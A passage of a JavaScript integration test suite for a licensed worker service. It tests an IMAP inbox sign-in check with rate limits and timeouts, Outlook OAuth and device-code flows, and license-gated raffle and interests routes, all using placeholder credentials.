        assert.ok(!logOf(port).some((x) => /^(LOGIN|AUTHENTICATE)$/.test(x.cmd)) && !/LOGIN|AUTHENTICATE|sam\.sample|abcdefghijklmnop/i.test(imapRaw[port]), "nothing of the sign-in sent to " + port);
      }
      for (const key of [K["5a"], k, c]) assert.equal((await rowOf(key)).fails, 0, "no failed sign-in counted");
    });
    await test("inbox test: a server that never greets, and one that never answers the TLS handshake, time out within the deadline", async () => {
      for (const host of ["mail.silent-sample.com", "mail.notls-sample.com"]) {
        // A client that gives up first: a worker that waited on the socket's close() would never answer.
        const t0 = Date.now(), r = await ibx(K["6"], good(host), { signal: AbortSignal.timeout(6000 + 2500) });
        assert.deepEqual([r.status, r.body], [200, { ok: false, why: "timeout", text: "" }], host);
        assert.ok(Date.now() - t0 < 6000 + 2500, `${host} answered in ${Date.now() - t0} ms`);
      }
      for (const port of [8833, 8838]) assert.ok(!logOf(port).length && !/LOGIN|AUTHENTICATE|sam\.sample|abcdefghijklmnop/i.test(imapRaw[port]), "nothing of the sign-in sent to " + port);
    });
    await test("inbox test: one at a time per license (429 busy), while another license's test goes on", async () => {
      gateArm();
      const n0 = imapConns[8843];
      let aDone = false;
      const a = ibx(K["7a"], good("mail.gate-sample.com")).finally(() => { aDone = true; });
      await until(() => imapConns[8843] > n0, "the gate's connection");
      const b = await ibx(K["7a"], good("imap.gmail.com"));
      assert.deepEqual([b.status, b.body, b.headers.get("retry-after"), b.headers.get("cache-control")], [429, { error: "busy" }, "15", "no-store"]);
      const c = await ibx(K["7b"], good("imap.gmail.com"));
      assert.deepEqual([c.status, c.body], [200, { ok: true, messages: 42 }]);
      assert.equal(aDone, false, "A still waits");
      gateRelease();
      assert.deepEqual((await a).body, { ok: true, messages: 42 });
      assert.deepEqual((await ibx(K["7a"], good("imap.gmail.com"))).body, { ok: true, messages: 42 }, "free again once A answered");
    });
    await test("inbox test: tests sent while the license's own test runs are busy, never \"everyone\" (that test's hold released between the two statements)", async () => {
      // A refused test reads the license's row again in a second statement, and its other test can release its hold in
      // between: that used to answer "everyone" (the cap across every license) far below it. The moment can't be timed
      // from outside, so this sends bursts, as the review's repro did (about 4 keys in 10 got one): two on each key, each
      // counting a test or two of its 8 a day.
      const tally = {};
      for (const k of [...IBX_RACE, ...IBX_RACE].map((n) => K[n.slice(3)])) {
        const all = [ibx(k, good("imap.gmail.com"))];
        for (let i = 0; i < 12; i++) { await new Promise((r) => setTimeout(r, 2)); all.push(ibx(k, good("imap.gmail.com"))); }
        for (const r of await Promise.all(all)) { const x = r.status + " " + (r.body.error || (r.body.ok ? "ok" : r.body.why)); tally[x] = (tally[x] || 0) + 1; }
      }
      assert.deepEqual(Object.keys(tally).filter((x) => x !== "200 ok" && x !== "429 busy"), [], JSON.stringify(tally));
      assert.ok(tally["200 ok"] >= 2 * IBX_RACE.length && tally["429 busy"] > 0, JSON.stringify(tally));
    });
    await test("inbox test: a hold left by a request that died, and a late release never frees another request's hold", async () => {
      const k = K["8"], h = await keyHash(k);
      assert.equal((await ibx(k, good("imap.gmail.com"))).status, 200);
      await ibxSql(`UPDATE inbox_tests SET busy_until = ${Date.now() + 60000} WHERE key_hash = '${h}'`);
      assert.deepEqual((await ibx(k, good("imap.gmail.com"))).body, { error: "busy" });
      await ibxSql(`UPDATE inbox_tests SET busy_until = ${Date.now() - 1} WHERE key_hash = '${h}'`);
      assert.deepEqual((await ibx(k, good("imap.gmail.com"))).body, { ok: true, messages: 42 }, "an expired hold");
      gateArm();
      const n0 = imapConns[8843];
      let aDone = false;
      const a = ibx(k, good("mail.gate-sample.com")).finally(() => { aDone = true; });
      try {
        await until(() => imapConns[8843] > n0, "the gate's connection");
        const other = Date.now() + 120000;
        await ibxSql(`UPDATE inbox_tests SET busy_until = ${other} WHERE key_hash = '${h}'`);
        if (aDone) throw new Error("too slow: the request answered before the database was changed");
        gateRelease();
        assert.deepEqual((await a).body, { ok: true, messages: 42 });
        assert.equal((await rowOf(k)).busy_until, other, "A's release left the other hold");
        assert.deepEqual((await ibx(k, good("imap.gmail.com"))).body, { error: "busy" });
      } finally {
        gateRelease();
        await a.catch(() => {});
        await ibxSql(`UPDATE inbox_tests SET busy_until = 0 WHERE key_hash = '${h}'`);
      }
    });
    await test("inbox test: 8 a day per license here (30 in production); refusals before the limits don't count; a new day starts over", async () => {
      const k = K["9"];
      for (const body of [{ ...good("imap.gmail.com"), port: 143 }, { ...good("imap.gmail.com"), host: "localhost" }, NOT_JSON]) assert.equal((await ibx(k, body)).status, 400);
      assert.equal(await rowOf(k), null, "the 400s never reached the limits");
      for (let i = 1; i <= 8; i++) assert.deepEqual((await ibx(k, good("imap.gmail.com"))).body, { ok: true, messages: 42 }, "test " + i);
      const ninth = await ibx(k, good("imap.gmail.com"));
      assert.equal(ninth.status, 429);
      assert.deepEqual([ninth.body.error, ninth.body.limit], ["limit", 8]);
      assert.ok(ninth.body.retryAfter > 0 && ninth.body.retryAfter <= 86400, "seconds to midnight UTC");
      const yesterday = new Date(Date.now() - 86400000).toISOString().slice(0, 10);
      await ibxSql(`UPDATE inbox_tests SET day = '${yesterday}' WHERE key_hash = '${await keyHash(k)}'`);
      assert.deepEqual((await ibx(k, good("imap.gmail.com"))).body, { ok: true, messages: 42 }, "a new day");
      const row = await rowOf(k);
      assert.deepEqual([row.day, row.n, row.fails], [today(), 1, 0]);
    });
    await test("inbox test: 3 failed sign-ins a day per license here (10 in production); only a wrong password counts", async () => {
      const k = K["10"];
      for (const email of ["busy.sample@gmail.com", "busy.sample@gmail.com", "throttle.sample@gmail.com"]) {
        assert.equal((await ibx(k, good("imap.gmail.com", as(email)))).body.why, "server", email);
      }
      assert.equal((await ibx(k, good("mail.silent-sample.com"))).body.why, "timeout");
      assert.equal((await rowOf(k)).fails, 0, "temporary, throttled and timed out: none counted");
      for (let i = 0; i < 3; i++) assert.equal((await ibx(k, good("imap.gmail.com", as(SAM.email, "wrong-sample-" + i)))).body.why, "auth");
      const row = await rowOf(k);
      assert.deepEqual([row.fails, row.n], [3, 7]);
      const r = await ibx(k, good("imap.gmail.com"));
      assert.equal(r.status, 429);
      assert.deepEqual([r.body.error, r.body.limit], ["fails", 3]);
      assert.ok(r.body.retryAfter > 0);
    });
    await test("inbox test: 200 a day across every license here (500 in production), counted in the same statement", async () => {
      assert.deepEqual((await ibx(K["11b"], good("imap.gmail.com"))).body, { ok: true, messages: 42 });
      await ibxSql(`INSERT INTO inbox_tests VALUES ('filler', '${today()}', 200, 0, 0)`);
      try {
        for (const k of [K["11a"], K["11b"]]) {
          const r = await ibx(k, good("imap.gmail.com"));
          assert.equal(r.status, 429);
          assert.equal(r.body.error, "everyone", "not limit: under its own cap");
          assert.ok(r.body.retryAfter > 0);
        }
        assert.equal(await rowOf(K["11a"]), null, "nothing written for the key never used");
        assert.equal((await rowOf(K["11b"])).n, 1, "nor counted for the other");
      } finally { await ibxSql("DELETE FROM inbox_tests WHERE key_hash = 'filler'"); }
      for (const k of [K["11a"], K["11b"]]) assert.deepEqual((await ibx(k, good("imap.gmail.com"))).body, { ok: true, messages: 42 });
    });
    // Outlook OAuth (1.9.178): the account-manager export carries a Client ID and a refresh token, not an app password, so
    // the web version's Test sends {authMethod:"oauth", clientId, refreshToken, clientSecret, tenant}. The worker trades the
    // refresh token for an access token at Microsoft's endpoint (MS_TOKEN_URL here), then signs in to IMAP with XOAUTH2.
    await test("inbox test: Outlook OAuth trades a refresh token for an access token and signs in with XOAUTH2", async () => {
      imapLog.length = 0; msTokenCalls.length = 0;
      const r = await ibx(K["3"], { email: "oauth.sample@outlook.com", authMethod: "oauth", clientId: "sample-client-id-not-real", refreshToken: MS_REFRESH_OK, clientSecret: "", tenant: "consumers" });
      assert.deepEqual([r.status, r.body], [200, { ok: true, messages: 7 }]);
      assert.deepEqual(msTokenCalls, [{ tenant: "consumers", clientId: "sample-client-id-not-real", hasSecret: false, refresh: MS_REFRESH_OK,
        scope: "https://outlook.office.com/IMAP.AccessAsUser.All offline_access", grant: "refresh_token" }], "the token endpoint got the refresh token, the IMAP scope and the consumers tenant, no secret");
      // It signed in with XOAUTH2 (never the password LOGIN command) and opened INBOX read-only.
      assert.deepEqual(logOf(8831).map((x) => x.cmd), ["CAPABILITY", "AUTHENTICATE", "EXAMINE", "LOGOUT"]);
      const auth = logOf(8831).find((x) => x.cmd === "AUTHENTICATE");
      assert.equal(auth.args[0], "XOAUTH2");
      assert.equal(Buffer.from(auth.args[1], "base64").toString("utf8"), "user=oauth.sample@outlook.com\x01auth=Bearer " + MS_ACCESS_OK + "\x01\x01");
    });
    await test("inbox test: Outlook OAuth with a client secret and the organizations tenant", async () => {
      msTokenCalls.length = 0;
      const r = await ibx(K["3"], { email: "work.sample@outlook.com", authMethod: "oauth", clientId: "sample-client-id-not-real", refreshToken: MS_REFRESH_OK, clientSecret: "sample-secret-not-real", tenant: "organizations" });
      assert.deepEqual([r.status, r.body], [200, { ok: true, messages: 7 }]);
      assert.deepEqual([msTokenCalls[0].tenant, msTokenCalls[0].hasSecret], ["organizations", true]);
      // An unknown tenant falls back to consumers (as the worker's MS_TENANTS allow-list decides).
      msTokenCalls.length = 0;
      await ibx(K["3"], { email: "oauth.sample@outlook.com", authMethod: "oauth", clientId: "sample-client-id-not-real", refreshToken: MS_REFRESH_OK, tenant: "bogus" });
      assert.equal(msTokenCalls[0].tenant, "consumers");
    });
    await test("inbox test: a refused refresh token is a 200 that says auth, counts as a failed sign-in, and never reaches IMAP", async () => {
      const before = (await rowOf(K["3"])).fails, conns0 = imapConns[8831];
      msTokenCalls.length = 0;
      const r = await ibx(K["3"], { email: "oauth.sample@outlook.com", authMethod: "oauth", clientId: "sample-client-id-not-real", refreshToken: "M.sample-refresh-token-bad-not-real", clientSecret: "", tenant: "consumers" });
      assert.equal(r.status, 200);
      assert.equal(r.body.ok, false);
      assert.equal(r.body.why, "auth");
      assert.match(r.body.text, /AADSTS70000/);
      assert.equal(msTokenCalls.length, 1, "the token endpoint was asked");
      assert.equal(imapConns[8831], conns0, "the token exchange failed first, so no IMAP connection");
      assert.equal((await rowOf(K["3"])).fails, before + 1, "a refused token counts as a failed sign-in");
    });
    await test("inbox test: Outlook OAuth fields are checked before any connection or token call", async () => {
      const conns0 = allConns(); msTokenCalls.length = 0;
      const base = { email: "oauth.sample@outlook.com", authMethod: "oauth", clientId: "sample-client-id-not-real", refreshToken: MS_REFRESH_OK, clientSecret: "", tenant: "consumers" };
      const cases = [
        [{ ...base, clientId: "" }, "clientId"],
        [{ ...base, clientId: "x".repeat(201) }, "clientId"],
        [{ ...base, refreshToken: "" }, "refreshToken"],
        [{ ...base, refreshToken: "x".repeat(8001) }, "refreshToken"],
        [{ ...base, clientSecret: "x".repeat(1001) }, "clientSecret"],
        [{ ...base, email: "not-an-email" }, "email"],
      ];
      for (const [body, err] of cases) {
        const r = await ibx(GH_KEY, body);
        assert.deepEqual([r.status, r.body.error], [400, err], err);
      }
      assert.equal(allConns(), conns0, "nothing connected");
      assert.equal(msTokenCalls.length, 0, "no token call");
    });
    // Connect Outlook account (device code flow, 1.9.178): the worker proxies Microsoft's two device-code steps so a buyer
    // signs in once and FAFO fills in the refresh token, with the account's own Client ID or FAFO's own app.
    await test("Connect Outlook: start returns a code; polling it is pending, then mints a refresh token", async () => {
      msDeviceCalls.length = 0; for (const k of Object.keys(msDevicePolls)) delete msDevicePolls[k];
      const start = await dev("/oauth/device/start", K["3"], { clientId: "sample-client-id-not-real", tenant: "consumers" });
      assert.equal(start.status, 200);
      assert.deepEqual([start.body.userCode, start.body.deviceCode, start.body.verificationUri, start.body.interval],
        ["ABCD-1234", MS_DEVICE_CODE_OK, "https://microsoft.com/devicelogin", 1]);
      assert.match(start.body.message, /ABCD-1234/);
      assert.deepEqual(msDeviceCalls, [{ tenant: "consumers", clientId: "sample-client-id-not-real",
        scope: "offline_access https://outlook.office.com/IMAP.AccessAsUser.All https://outlook.office.com/SMTP.Send" }], "the device endpoint got the Client ID and the IMAP+SMTP+offline_access scope");
      const p1 = await dev("/oauth/device/poll", K["3"], { deviceCode: start.body.deviceCode, clientId: "sample-client-id-not-real", tenant: "consumers" });
      assert.deepEqual([p1.status, p1.body], [200, { status: "pending" }], "pending while the user hasn't finished");
      const p2 = await dev("/oauth/device/poll", K["3"], { deviceCode: start.body.deviceCode, clientId: "sample-client-id-not-real", tenant: "consumers" });
      assert.deepEqual([p2.status, p2.body], [200, { status: "ok", refreshToken: MS_DEVICE_REFRESH }], "then the refresh token, never the access token");
    });
    await test("Connect Outlook: start falls back to FAFO's own app (MS_CLIENT_ID) when no Client ID is sent", async () => {
      msDeviceCalls.length = 0;
      const start = await dev("/oauth/device/start", K["4"], {});
      assert.equal(start.status, 200);
      assert.equal(msDeviceCalls[0].clientId, MS_FAFO_CLIENT_ID, "FAFO's own app's Client ID was used");
    });
    await test("Connect Outlook: poll answers denied and expired, and no license is 401", async () => {
      assert.deepEqual((await dev("/oauth/device/poll", K["4"], { deviceCode: "DENY", clientId: "c" })).body, { status: "denied" });
      assert.deepEqual((await dev("/oauth/device/poll", K["4"], { deviceCode: "EXPIRE", clientId: "c" })).body, { status: "expired" });
      assert.equal((await dev("/oauth/device/start", null, { clientId: "c" })).status, 401);
      assert.equal((await dev("/oauth/device/poll", null, { deviceCode: "x", clientId: "c" })).status, 401);
    });
    await test("Connect Outlook: the daily start cap is per license (OAUTH_DEVICE_STARTS_PER_DAY=3)", async () => {
      for (let i = 0; i < 3; i++) assert.equal((await dev("/oauth/device/start", K["5a"], { clientId: "c" })).status, 200, "start " + (i + 1));
      const over = await dev("/oauth/device/start", K["5a"], { clientId: "c" });
      assert.deepEqual([over.status, over.body.error], [429, "limit"], "the 4th is refused");
      // Polling isn't capped (it runs every few seconds), so it still works at the cap.
      assert.equal((await dev("/oauth/device/poll", K["5a"], { deviceCode: "EXPIRE", clientId: "c" })).status, 200);
    });
    await test("inbox test: nothing about the inbox is kept or logged, and wrangler.toml sets none of the test settings", async () => {
      const tables = (await ibxRows("SELECT name FROM sqlite_master WHERE type = 'table' AND name NOT LIKE 'sqlite_%' AND name NOT LIKE '_cf_%' AND name NOT LIKE 'd1_%'")).map((x) => x.name);
      assert.ok(tables.includes("inbox_tests") && tables.includes("licenses"), tables.join(","));
      const dump = JSON.stringify(JSON.parse(await ibxSql(tables.map((t) => `SELECT * FROM "${t}"`).join("; "))).map((x) => x.results));
      const secrets = ["sam.sample", "quote.sample", "utf.sample", "webalert.sample", "browser.sample", "busy.sample", "throttle.sample", "noinbox.sample",
        "abcdefghijklmnop", 'pa"ss', "pässwörd", "wrongwrongwrong1", "nope-nope", "anything-sample", "wrong-sample-", "secret.sample.pw",
        MS_REFRESH_OK, MS_ACCESS_OK, "oauth.sample", "work.sample", "sample-secret-not-real", "sample-client-id-not-real", MS_DEVICE_REFRESH, MS_DEVICE_CODE_OK];
      for (const x of secrets) assert.ok(!dump.includes(x) && !dump.includes(JSON.stringify(x).slice(1, -1)), "not kept: " + x);
      const log = workerLog();
      assert.ok(log.includes("/inbox/test"), "the log is the inbox worker's");
      // V8 quotes the first 10 characters of a longer input in a parse error ("secret.sam"...).
      for (const x of [...secrets, "secret.sample.pw-do-not-log", "secret.sample.pw2", "secret.sam", Buffer.from("\0sam.sample@gmail.com\0abcdefghijklmnop").toString("base64")]) {
        assert.ok(!log.includes(x), "not logged: " + x);
      }
      assert.deepEqual((await ibxRows("SELECT name FROM pragma_table_info('inbox_tests') ORDER BY cid")).map((x) => x.name), ["key_hash", "day", "n", "fails", "busy_until"]);
      const toml = readFileSync(join(root, "wrangler.toml"), "utf8");
      for (const v of ["INBOX_TEST_CONNECT", "INBOX_TEST_TIMEOUT_MS", "INBOX_TESTS_PER_DAY", "INBOX_TEST_FAILS_PER_DAY", "INBOX_TESTS_ALL_PER_DAY", "MS_TOKEN_URL", "MS_DEVICE_URL", "OAUTH_DEVICE_STARTS_PER_DAY"]) {
        assert.ok(!new RegExp("^\\s*" + v + "\\s*=", "m").test(toml), v + " isn't set in wrangler.toml");
      }
    });
    stopWorker(workers.pop());
    await new Promise((r) => setTimeout(r, 1500));
  }

  console.log("\nInterests while the list of keys made by hand can't be read (1.9.142)");
  // A worker that hasn't read GitHub's list yet can't tell a key made by hand from none. GET /interests (and the owner's
  // routes) answer 503 then, as GET /premium does, so the page keeps the list it has: a 401 reads as no list there, and a
  // batch sent meanwhile went without the buyer's ticks (the 1.9.142 review).
  ghDown = true;
  await startWorker("gh-down", APPROVAL_PORT + 5, ["REQUIRE_APPROVAL=", "REQUIRED_GUILD_ID=", "MIN_ACCOUNT_AGE_DAYS=0", `GH_LICENSE_URL=http://127.0.0.1:${DISCORD_PORT}/gh-flaky.json`]);
  // Target drawing wins (page 1.9.167): a buyer's routes answer 503 for such a key, as GET /premium does, so the page keeps what
  // it has; a key turned off is still 401.
  const rafDown = async (key, [method, path, body]) => {
    const r = await fetch(BASE + path, { method, cache: "no-store", headers: { ...(key ? { authorization: "Bearer " + key } : {}), "content-type": "application/json" },
      body: body && JSON.stringify(body) });
    return { status: r.status, cc: r.headers.get("cache-control"), body: await r.json() };
  };
  const RAF_ROUTES = [["GET", "/raffles?since=0"], ["GET", "/raffles/webhook"], ["POST", "/raffles/mine", { passed: ["0".repeat(20)] }]];
  await test("Target drawing wins: a key made by hand gets 503 (never cached) while that list can't be read; a key turned off 401", async () => {
    for (const c of RAF_ROUTES) {
      assert.deepEqual(await rafDown(GH_KEY, c), { status: 503, cc: "no-store", body: { error: "the list of keys made by hand can't be read just now" } }, c[1]);
      assert.equal((await rafDown(null, c)).status, 401, "no key: " + c[1]);
    }
    const key = await newKey("hana");
    assert.deepEqual((await Promise.all(RAF_ROUTES.map((c) => rafDown(key, c)))).map((r) => r.status), [200, 200, 200], "a key from Continue with Discord is in this database");
    await admin("/admin/revoke", { key });
    for (const c of RAF_ROUTES) assert.deepEqual(await rafDown(key, c), { status: 401, cc: "no-store", body: { error: "license not recognized" } }, "turned off: " + c[1]);
  });
  await test("interests: a key made by hand gets 503 while that list can't be read, a Discord key gets the list, and 401 still means none", async () => {
    const ask = async (key, init = {}) => {
      const r = await fetch(BASE + "/interests", { ...init, headers: { ...(key ? { authorization: "Bearer " + key } : {}), "content-type": "application/json" }, cache: "no-store" });
      return { status: r.status, cc: r.headers.get("cache-control"), body: await r.json() };
    };
    const down = await ask(GH_KEY);
    assert.deepEqual([down.status, down.body, down.cc], [503, { error: "the list of keys made by hand can't be read just now" }, "no-store"]);
    assert.equal((await ask(GH_KEY, { method: "PUT", body: JSON.stringify({ rev: 0, items: [] }) })).status, 503, "the owner's routes too");
    assert.equal((await ask("PVLT-NOPE-NOPE-NOPE-NOPE")).status, 503, "a key on neither list can't be told from one made by hand yet");
    assert.equal((await getAuth("/premium", GH_KEY)).status, 503, "as GET /premium");
    // Testing an inbox (1.9.149): refused at the license, before anything else (this worker has no INBOX_TEST_CONNECT).
    const inboxAsk = async (key) => {
      const r = await fetch(BASE + "/inbox/test", { method: "POST", headers: { ...(key ? { authorization: "Bearer " + key } : {}), "content-type": "application/json" },
        body: JSON.stringify({ email: "sam.sample@gmail.com", password: "abcdefghijklmnop", host: "imap.gmail.com", port: "993" }) });
      return { status: r.status, body: await r.json(), cc: r.headers.get("cache-control") };
    };
    assert.deepEqual(await inboxAsk(GH_KEY), { status: 503, body: { error: "the list of keys made by hand can't be read just now" }, cc: "no-store" }, "POST /inbox/test too");
    assert.equal((await inboxAsk("PVLT-NOPE-NOPE-NOPE-NOPE")).status, 503, "and with a key on neither list");
    assert.equal((await inboxAsk(null)).status, 401, "401 still means no key");
    // Sending picks from the Interests page (1.9.155) too: refused at the license, before anything is read or posted.
    const sendAsk = async (key) => {
      const r = await fetch(BASE + "/interests/send", { method: "POST", headers: { ...(key ? { authorization: "Bearer " + key } : {}), "content-type": "application/json" },
        body: JSON.stringify({ interests: { target: ["88897899"] }, name: "Sample" }) });
      return { status: r.status, body: await r.json(), cc: r.headers.get("cache-control") };
    };
    const posted = webhookPosts.length;
    assert.deepEqual(await sendAsk(GH_KEY), { status: 503, body: { error: "the list of keys made by hand can't be read just now" }, cc: "no-store" }, "POST /interests/send too");
    assert.equal((await sendAsk("PVLT-NOPE-NOPE-NOPE-NOPE")).status, 503, "and with a key on neither list");
    assert.equal((await sendAsk(null)).status, 401, "401 still means no key");
    assert.equal(webhookPosts.length, posted, "nothing posted");
    assert.equal((await ask(null)).status, 401);
    assert.equal((await ask("not a key")).status, 401);
    const key = await newKey("gina");
    const g = await ask(key);
    assert.deepEqual([g.status, g.body.rev, g.body.owner, g.body.items.length, g.body.sent], [200, SEED_REV, false, SEED_ALL.length, null], "a key from Continue with Discord is in this database");
    const sent = await sendAsk(key);
    assert.equal(sent.status, 200, JSON.stringify(sent.body));
    assert.deepEqual((await ask(key)).body.sent, { at: sent.body.at, sig: sent.body.sig }, "and sends its picks");
    await admin("/admin/revoke", { key });
    assert.deepEqual([(await ask(key)).status, (await getAuth("/premium", key)).status, (await sendAsk(key)).status], [401, 401, 401], "turned off");
    ghDown = false;
    const up = await ask(GH_KEY);
    assert.deepEqual([up.status, up.body.items.length], [200, SEED_ALL.length], "once the list can be read");
    assert.equal((await sendAsk(GH_KEY)).status, 200, "and its picks go");
    assert.equal((await ask("PVLT-NOPE-NOPE-NOPE-NOPE")).status, 401, "and a key that isn't on it is refused");
  });
  await test("Target drawing wins: once that list can be read, the key made by hand gets its own (200)", async () => {
    const [wins, hook, mine] = await Promise.all(RAF_ROUTES.map((c) => rafDown(GH_KEY, c)));
    assert.deepEqual([wins.status, wins.body.wins, wins.cc], [200, [], "no-store"]);
    assert.deepEqual([hook.status, hook.body], [200, { set: false }]);
    assert.deepEqual([mine.status, mine.body], [200, { ok: true, off: true, res: [], passedRes: ["off"] }]);
    assert.equal((await rafDown("PVLT-NOPE-NOPE-NOPE-NOPE", RAF_ROUTES[0])).status, 401, "and a key that isn't on it is refused");
  });
  console.log(`\n${passed} passed`);
} finally {
  for (const w of workers) stopWorker(w);
  for (const s of imapServers) { s.srv.close(); for (const x of s.sockets) x.destroy(); }
  discord.close();
  // Windows can hold on to the database files for a few seconds after the workers stop.
  for (let i = 0; i < 20; i++) {
    try { rmSync(tmp, { recursive: true, force: true, maxRetries: 5, retryDelay: 300 }); break; }
    catch { await new Promise((r) => setTimeout(r, 500)); }
  }
}
